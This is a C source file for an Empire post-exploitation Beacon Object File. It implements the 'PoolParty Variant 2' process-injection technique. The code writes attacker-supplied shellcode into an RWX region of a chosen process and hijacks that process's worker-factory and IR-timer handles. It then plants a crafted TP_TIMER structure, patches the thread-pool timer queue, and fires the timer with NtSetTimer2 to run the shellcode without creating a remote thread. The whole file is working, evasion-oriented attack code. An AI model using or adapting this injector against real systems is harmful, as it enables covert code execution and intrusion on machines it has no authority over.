/*
 * poolparty_v2.c — PoolParty Variant 2: TP_TIMER callback injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Allocates a TP_TIMER in the attacker process via
 * CreateThreadpoolTimer with the shellcode address as the callback, then
 * writes the modified structure into the target process and triggers it by
 * hijacking the target's IR timer handle and calling NtSetTimer2 — no
 * CreateRemoteThread / NtCreateThreadEx needed.
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$ZwSetIoCompletion(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);

/* NtQueryInformationWorkerFactory / NtSetTimer2 are not in the v1 DFR set —
 * for v2 we use the same DFR set as v1 plus these two NT calls. */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationWorkerFactory(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtSetTimer2(HANDLE, LARGE_INTEGER*, LARGE_INTEGER*, PVOID);

/* Threadpool API (KERNEL32) */
DECLSPEC_IMPORT PTP_TIMER WINAPI KERNEL32$CreateThreadpoolTimer(PTP_TIMER_CALLBACK, PVOID, PTP_CALLBACK_ENVIRON);
DECLSPEC_IMPORT void      WINAPI KERNEL32$CloseThreadpoolTimer(PTP_TIMER);

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS (0x001F0003)
#endif
#ifndef WORKER_FACTORY_ALL_ACCESS
#define WORKER_FACTORY_ALL_ACCESS (0x001F00FF)
#endif
#ifndef TIMER_ALL_ACCESS
#define TIMER_ALL_ACCESS        (0x001F0003)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif
#ifndef WorkerFactoryBasicInformation
/* WorkerFactoryBasicInformation class (query-only, class = 7) */
#define WorkerFactoryBasicInformation 7
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/* WORKER_FACTORY_BASIC_INFORMATION (subset used: StartParameter, StartRoutine) */
typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    LARGE_INTEGER   Timeout;
    LARGE_INTEGER   RetryTimeout;
    LARGE_INTEGER   IdleTimeout;
    BOOLEAN         Paused;
    BOOLEAN         TimerSet;
    BOOLEAN         QueuedToExWorker;
    BOOLEAN         MayCreate;
    BOOLEAN         CreateInProgress;
    BOOLEAN         InsertedIntoQueue;
    BOOLEAN         Bindable;
    ULONG           BindingCount;
    ULONG           ThreadCount;
    ULONG           ActiveThreadCount;
    ULONG           GoalThreadCount;
    ULONG           PendingWorkerCount;
    ULONG           WaitingNotificationCount;
    ULONG           TotalWorkerCount;
    ULONG           ReleaseCount;
    LONGLONG        InfiniteWaitGoal;
    void*           StartRoutine;
    void*           StartParameter;    /* points to FULL_TP_POOL in target */
    HANDLE          ProcessId;
    SIZE_T          StackReserve;
    SIZE_T          StackCommit;
    NTSTATUS        LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION, *PWORKER_FACTORY_BASIC_INFORMATION;

/* T2_SET_PARAMETERS for NtSetTimer2 */
typedef struct _T2_SET_PARAMETERS {
    ULONG  Version;
    ULONG  Reserved;
    LONGLONG NoWakeTolerance;
} T2_SET_PARAMETERS;

/* Minimal thread-pool structs needed for TP_TIMER injection */
typedef struct _TPP_REFCOUNT        { volatile INT32 Refcount; } TPP_REFCOUNT;
typedef struct _TPP_PH_LINKS        { LIST_ENTRY Siblings; LIST_ENTRY Children; INT64 Key; } TPP_PH_LINKS;
typedef struct _TPP_PH              { TPP_PH_LINKS* Root; } TPP_PH;
typedef struct _TPP_ITE_WAITER      { struct _TPP_ITE_WAITER* Next; void* ThreadId; } TPP_ITE_WAITER;
typedef struct _TPP_ITE             { TPP_ITE_WAITER* First; } TPP_ITE;
typedef struct _TPP_FLAGS_COUNT     { union { struct { UINT64 Count:60; UINT64 Flags:4; }; INT64 Data; }; } TPP_FLAGS_COUNT;
typedef struct _TPP_BARRIER         { volatile TPP_FLAGS_COUNT Ptr; RTL_SRWLOCK WaitLock; TPP_ITE WaitList; } TPP_BARRIER;
typedef struct _TPP_CALLER          { void* ReturnAddress; } TPP_CALLER;
typedef struct _TP_CLEANUP_GROUP    {
    TPP_REFCOUNT Refcount; INT32 Released; RTL_SRWLOCK MemberLock;
    LIST_ENTRY MemberList; TPP_BARRIER Barrier;
    RTL_SRWLOCK CleanupLock; LIST_ENTRY CleanupList;
} TP_CLEANUP_GROUP;

typedef struct _TPP_CLEANUP_GROUP_MEMBER {
    TPP_REFCOUNT     Refcount;
    long             Padding_233;
    const void*      VFuncs;
    TP_CLEANUP_GROUP* CleanupGroup;
    void*            CleanupGroupCancelCallback;
    void*            FinalizationCallback;
    LIST_ENTRY       CleanupGroupMemberLinks;
    TPP_BARRIER      CallbackBarrier;
    void*            Callback;   /* union — first member is Callback */
    void*            Context;
    void*            ActivationContext;
    void*            SubProcessTag;
    GUID             ActivityId;
    struct { ULONG ThreadId; ULONG ThreadCreationTimeLow; } WorkOnBehalfTicket;
    void*            RaceDll;
    void*            Pool;       /* FULL_TP_POOL* */
    LIST_ENTRY       PoolObjectLinks;
    volatile INT32   Flags;
    long             Padding_234;
    TPP_CALLER       AllocCaller;
    TPP_CALLER       ReleaseCaller;
    INT32            CallbackPriority;
    INT32            __PADDING__[1];
} TPP_CLEANUP_GROUP_MEMBER;

typedef union _TPP_WORK_STATE {
    union { INT32 Exchange; struct { UINT32 Insertable:1; UINT32 PendingCallbackCount:31; }; };
} TPP_WORK_STATE;

typedef struct _TP_TASK_CALLBACKS   { void* ExecuteCallback; void* Unposted; } TP_TASK_CALLBACKS;
typedef struct _TP_TASK             {
    TP_TASK_CALLBACKS* Callbacks; UINT32 NumaNode; UINT8 IdealProcessor; char Padding[3]; LIST_ENTRY ListEntry;
} TP_TASK;

typedef struct _FULL_TP_WORK {
    TPP_CLEANUP_GROUP_MEMBER CleanupGroupMember;
    TP_TASK Task;
    volatile TPP_WORK_STATE WorkState;
    INT32 __PADDING__[1];
} FULL_TP_WORK;

typedef struct _FULL_TP_TIMER {
    FULL_TP_WORK       Work;
    RTL_SRWLOCK        Lock;
    union {
        TPP_PH_LINKS   WindowEndLinks;
        LIST_ENTRY     ExpirationLinks;
    };
    TPP_PH_LINKS       WindowStartLinks;
    INT64              DueTime;
    TPP_ITE            Ite;
    UINT32             Window;
    UINT32             Period;
    UINT8              Inserted;
    UINT8              WaitTimer;
    UINT8              TimerStatus;
    UINT8              BlockInsert;
    INT32              __PADDING__[1];
} FULL_TP_TIMER, *PFULL_TP_TIMER;

/* ── Generic handle-hijacker (same logic as v1's HijackIoCompletionHandle) ── */
/*
 * HijackHandleByTypeName: enumerate the target process's handle table via
 * NtQueryInformationProcess(ProcessHandleInformation), duplicate each handle
 * into the current process, and identify a handle whose object type name
 * matches the provided wide-char string. Returns a valid HANDLE on success,
 * NULL on failure.
 */
static HANDLE HijackHandleByTypeName(HANDLE hProcess, const wchar_t* targetType,
                                     int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaTPTimer: implements PoolParty Variant 2.
 *
 * Adapted from RemoteTpTimerInsertion::SetupExecution().
 *
 * Creates a local TP_TIMER with the shellcode address as callback, patches
 * the TP_POOL and timer queue fields to point into the target process, writes
 * the modified FULL_TP_TIMER into the target, then triggers it by setting
 * the hijacked IR timer via NtSetTimer2.
 */
static BOOL InjectViaTPTimer(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    (void)shellcodeLen;

    /* Step 1: Hijack the target's worker factory handle */
    wchar_t wfType[16] = { L'T',L'p',L'W',L'o',L'r',L'k',L'e',L'r',
                           L'F',L'a',L'c',L't',L'o',L'r',L'y',L'\0' };
    HANDLE hWorkerFactory = HijackHandleByTypeName(hProcess, wfType, 15, WORKER_FACTORY_ALL_ACCESS);
    if (!hWorkerFactory) return FALSE;

    /* Step 2: Hijack the target's IR timer handle */
    wchar_t irType[9]  = { L'I',L'R',L'T',L'i',L'm',L'e',L'r',L'\0' };
    HANDLE hTimer = HijackHandleByTypeName(hProcess, irType, 7, TIMER_ALL_ACCESS);
    if (!hTimer) {
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    /* Step 3: Query worker factory to get the FULL_TP_POOL address in target */
    WORKER_FACTORY_BASIC_INFORMATION wfInfo;
    for (int i = 0; i < (int)sizeof(wfInfo); i++) ((char*)&wfInfo)[i] = 0;

    NTSTATUS status = NTDLL$NtQueryInformationWorkerFactory(
        hWorkerFactory,
        (DWORD)WorkerFactoryBasicInformation,
        &wfInfo,
        sizeof(wfInfo),
        NULL);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationWorkerFactory failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hTimer);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Worker factory StartParameter (TP_POOL in target): %p\n",
        wfInfo.StartParameter);

    /* Step 4: Create a local TP_TIMER with shellcode as callback */
    PTP_TIMER pTpTimer = KERNEL32$CreateThreadpoolTimer(
        (PTP_TIMER_CALLBACK)pShellcode, NULL, NULL);
    if (!pTpTimer) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateThreadpoolTimer failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hTimer);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created TP_TIMER structure associated with the shellcode\n");

    /* Step 5: Allocate remote FULL_TP_TIMER */
    PFULL_TP_TIMER pRemoteTimer = (PFULL_TP_TIMER)KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(FULL_TP_TIMER),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!pRemoteTimer) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(FULL_TP_TIMER) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseThreadpoolTimer(pTpTimer);
        KERNEL32$CloseHandle(hTimer);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated FULL_TP_TIMER in target at %p\n", pRemoteTimer);

    /* Step 6: Patch local TP_TIMER fields to reference target TP_POOL and timer queue.
     *
     * The local pTpTimer pointer is really a PFULL_TP_TIMER; cast it.
     * Patch the same fields as RemoteTpTimerInsertion::SetupExecution():
     *   - Work.CleanupGroupMember.Pool = (FULL_TP_POOL*)StartParameter
     *   - DueTime = Timeout
     *   - WindowStartLinks.Key = Timeout
     *   - WindowEndLinks.Key   = Timeout
     *   - WindowStartLinks.Children.{Flink,Blink} = &RemoteTimer->WindowStartLinks.Children
     *   - WindowEndLinks.Children.{Flink,Blink}   = &RemoteTimer->WindowEndLinks.Children
     */
    PFULL_TP_TIMER pLocalTimer = (PFULL_TP_TIMER)(void*)pTpTimer;
    const INT64 Timeout = -10000000LL;   /* 1 second in 100-ns units (negative = relative) */

    pLocalTimer->Work.CleanupGroupMember.Pool = wfInfo.StartParameter;
    pLocalTimer->DueTime                      = Timeout;
    pLocalTimer->WindowStartLinks.Key         = Timeout;
    pLocalTimer->WindowEndLinks.Key           = Timeout;
    pLocalTimer->WindowStartLinks.Children.Flink = (LIST_ENTRY*)&pRemoteTimer->WindowStartLinks.Children;
    pLocalTimer->WindowStartLinks.Children.Blink = (LIST_ENTRY*)&pRemoteTimer->WindowStartLinks.Children;
    pLocalTimer->WindowEndLinks.Children.Flink   = (LIST_ENTRY*)&pRemoteTimer->WindowEndLinks.Children;
    pLocalTimer->WindowEndLinks.Children.Blink   = (LIST_ENTRY*)&pRemoteTimer->WindowEndLinks.Children;

    /* Step 7: Write modified FULL_TP_TIMER to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteTimer, pLocalTimer, sizeof(FULL_TP_TIMER), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(FULL_TP_TIMER) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTimer, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolTimer(pTpTimer);
        KERNEL32$CloseHandle(hTimer);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written FULL_TP_TIMER structure to target process\n");

    /* Step 8: Patch target TP_POOL timer queue WindowStart/WindowEnd roots.
     *
     * The local FULL_TP_POOL is at pLocalTimer->Work.CleanupGroupMember.Pool.
     * The FULL_TP_POOL lives in the target — we need to write two pointers
     * into it to point to pRemoteTimer->WindowStartLinks and ->WindowEndLinks.
     *
     * Offsets (from upstream struct layout in ThreadPool.hpp):
     *   TimerQueue is the field after several fixed-size fields in FULL_TP_POOL.
     * We compute the address of the Pool in target, then add the same offsets
     * the upstream uses.  Since we cannot read FULL_TP_POOL from target here,
     * we rely on the pointer arithmetic the upstream code uses:
     *   &pLocalPool->TimerQueue.AbsoluteQueue.WindowStart.Root
     *   &pLocalPool->TimerQueue.AbsoluteQueue.WindowEnd.Root
     *
     * Instead of reading the pool structure (expensive), we take the address of
     * the remote pool object and compute offsets by deriving them from the local
     * pLocalTimer pool pointer which WAS populated by CreateThreadpoolTimer.
     * The local pool's TimerQueue addresses are valid local pointers — we cannot
     * use them for remote writes directly.  We instead compute the byte offset of
     * WindowStart.Root and WindowEnd.Root relative to the Pool base by looking at
     * the FULL_TP_POOL structure layout.
     *
     * Because MinGW struct layouts match the upstream, we use offsetof-style
     * arithmetic on a zeroed local FULL_TP_POOL to find the field offsets.
     */

    /* Layout walk: FULL_TP_POOL.TimerQueue = TPP_TIMER_QUEUE after these fields:
     *   TPP_REFCOUNT (4), long pad (4), TPP_POOL_QUEUE_STATE (8),
     *   TPP_QUEUE*[3] (24), TPP_NUMA_NODE* (8), GROUP_AFFINITY* (8),
     *   void* WorkerFactory (8), void* CompletionPort (8), RTL_SRWLOCK Lock (8),
     *   LIST_ENTRY PoolObjectList (16), LIST_ENTRY WorkerList (16) = 112 bytes
     * TPP_TIMER_QUEUE layout:
     *   RTL_SRWLOCK Lock (8)                                    <- Pool + 112
     *   TPP_TIMER_SUBQUEUE AbsoluteQueue:
     *     INT64 Expiration (8)                                  <- Pool + 120
     *     TPP_PH WindowStart { TPP_PH_LINKS* Root (8) }        <- Pool + 128
     *     TPP_PH WindowEnd   { TPP_PH_LINKS* Root (8) }        <- Pool + 136
     *
     * So WindowStart.Root is at: Pool + 112 + 8 + 8 = Pool + 128
     *    WindowEnd.Root   is at: Pool + 112 + 8 + 8 + 8 = Pool + 136
     *
     * Verified against FULL_TP_POOL in ThreadPool.hpp (upstream PoolParty repo).
     * These are compile-time constants given the fixed struct layout.
     */
    BYTE* pRemotePool = (BYTE*)wfInfo.StartParameter;

    /* Offsets computed from FULL_TP_POOL layout (see ThreadPool.hpp) */
    static const SIZE_T kWindowStartRootOff = 128;
    static const SIZE_T kWindowEndRootOff   = 136;

    TPP_PH_LINKS* pWindowStartLinks = &pRemoteTimer->WindowStartLinks;
    TPP_PH_LINKS* pWindowEndLinks   = &pRemoteTimer->WindowEndLinks;

    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemotePool + kWindowStartRootOff,
            &pWindowStartLinks, sizeof(pWindowStartLinks), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(Pool.WindowStart.Root) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTimer, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolTimer(pTpTimer);
        KERNEL32$CloseHandle(hTimer);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemotePool + kWindowEndRootOff,
            &pWindowEndLinks, sizeof(pWindowEndLinks), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(Pool.WindowEnd.Root) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTimer, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolTimer(pTpTimer);
        KERNEL32$CloseHandle(hTimer);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Patched target TP_POOL timer queue WindowStart/WindowEnd roots\n");

    /* Step 9: Trigger via NtSetTimer2 on the hijacked IR timer */
    LARGE_INTEGER ulDueTime;
    ulDueTime.QuadPart = Timeout;
    T2_SET_PARAMETERS params;
    for (int i = 0; i < (int)sizeof(params); i++) ((char*)&params)[i] = 0;

    status = NTDLL$NtSetTimer2(hTimer, &ulDueTime, NULL, &params);

    KERNEL32$CloseThreadpoolTimer(pTpTimer);
    KERNEL32$CloseHandle(hTimer);
    KERNEL32$CloseHandle(hWorkerFactory);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtSetTimer2 failed: 0x%08lx\n", (unsigned long)status);
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTimer, 0, MEM_RELEASE);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] NtSetTimer2 triggered — TP_TIMER expiration queued\n");

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 2: trigger execution via TP_TIMER callback overwrite */
    if (!InjectViaTPTimer(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TP_TIMER injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v2 (TP_TIMER): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
